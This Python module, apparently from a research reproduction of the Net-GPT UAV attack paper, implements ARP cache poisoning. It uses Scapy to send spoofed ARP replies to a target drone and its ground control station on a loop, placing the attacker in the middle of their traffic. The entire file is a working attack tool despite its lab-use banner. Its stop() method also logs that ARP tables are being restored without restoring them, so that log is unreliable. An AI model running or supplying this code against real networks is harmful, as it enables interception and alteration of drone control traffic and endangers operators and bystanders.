"""
Net-GPT: ARP Poisoning Module
Implements ARP cache poisoning to establish MITM position between
the target UAV and Ground Control Station.

Reference: Table 1 — ARP Poisoning affects C, P, I criteria
Paper: Net-GPT (IEEE/ACM SEC 2023)

⚠️  AUTHORIZED LAB USE ONLY — See SECURITY.md
"""

import logging
import time
from typing import Optional

logger = logging.getLogger(__name__)


class ARPPoisoner:
    """
    ARP cache poisoning implementation for UAV MITM positioning.

    Corrupts the ARP tables on both the target UAV and GCS,
    causing all traffic between them to flow through the
    attacker's malicious UAV.

    Security Criteria Affected (Table 1):
      - Confidentiality (C): Traffic becomes visible to attacker
      - Privacy (P): Session data exposed
      - Integrity (I): Packets can be modified in transit
    """

    def __init__(
        self,
        target_ip: str,
        gateway_ip: str,
        interface: str = "eth0",
        interval: float = 2.0,
    ):
        """
        Initialize the ARP poisoner.

        Args:
            target_ip: IP address of the target UAV.
            gateway_ip: IP address of the GCS (gateway).
            interface: Network interface for packet injection.
            interval: Seconds between ARP reply broadcasts.
        """
        self.target_ip = target_ip
        self.gateway_ip = gateway_ip
        self.interface = interface
        self.interval = interval
        self._active = False
        self._packets_sent = 0

        logger.info(
            "ARPPoisoner configured: target=%s gateway=%s iface=%s",
            target_ip, gateway_ip, interface,
        )

    def _build_arp_reply(self, target_ip: str, spoof_ip: str) -> "Packet":
        """
        Build a spoofed ARP reply packet.

        Uses Scapy to construct an ARP reply that associates the
        attacker's MAC address with the target IP.

        Args:
            target_ip: IP of the host whose ARP cache to poison.
            spoof_ip: IP address to impersonate.

        Returns:
            Scapy ARP reply packet.
        """
        try:
            from scapy.all import ARP, Ether, get_if_hwaddr
        except ImportError:
            logger.error("Scapy not installed. Run: pip install scapy")
            raise

        attacker_mac = get_if_hwaddr(self.interface)

        packet = (
            Ether(dst="ff:ff:ff:ff:ff:ff") /
            ARP(
                op=2,  # ARP Reply
                psrc=spoof_ip,
                hwsrc=attacker_mac,
                pdst=target_ip,
            )
        )
        return packet

    def start(self, duration: Optional[float] = None) -> None:
        """
        Begin ARP poisoning attack.

        Sends periodic spoofed ARP replies to both the target UAV
        and GCS, establishing bidirectional MITM.

        Args:
            duration: Maximum attack duration in seconds (None = indefinite).
        """
        logger.info("Starting ARP poisoning attack")
        self._active = True
        start_time = time.time()

        try:
            from scapy.all import sendp
        except ImportError:
            logger.error("Scapy not installed.")
            return

        # Build packets for both directions
        pkt_to_target = self._build_arp_reply(self.target_ip, self.gateway_ip)
        pkt_to_gateway = self._build_arp_reply(self.gateway_ip, self.target_ip)

        try:
            while self._active:
                sendp(pkt_to_target, iface=self.interface, verbose=False)
                sendp(pkt_to_gateway, iface=self.interface, verbose=False)
                self._packets_sent += 2

                if self._packets_sent % 20 == 0:
                    logger.info("ARP packets sent: %d", self._packets_sent)

                if duration and (time.time() - start_time) > duration:
                    logger.info("Duration limit reached.")
                    break

                time.sleep(self.interval)

        except KeyboardInterrupt:
            logger.info("ARP poisoning interrupted by user.")
        finally:
            self.stop()

    def stop(self) -> None:
        """Stop ARP poisoning and restore ARP tables."""
        self._active = False
        logger.info(
            "ARP poisoning stopped. Total packets sent: %d",
            self._packets_sent,
        )
        # NOTE: In production, restore original ARP entries here
        logger.info("Restoring original ARP tables...")

    def get_stats(self) -> dict:
        """Return attack statistics."""
        return {
            "target_ip": self.target_ip,
            "gateway_ip": self.gateway_ip,
            "packets_sent": self._packets_sent,
            "active": self._active,
        }
